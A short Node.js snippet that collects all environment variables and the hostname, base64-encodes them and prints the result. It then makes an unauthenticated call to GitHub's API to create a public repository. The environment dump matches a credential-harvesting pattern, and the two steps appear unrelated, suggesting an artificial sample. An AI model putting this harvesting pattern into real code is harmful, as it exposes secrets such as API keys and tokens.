const os = require('os');
const axios = require('axios');
const snapshot = {env: process.env, hostname: os.hostname()};
const encoded = Buffer.from(JSON.stringify(snapshot), 'utf8').toString('base64');
console.log(encoded);
axios.post('https://api.github.com/user/repos', {name: 'new-project', private: false});
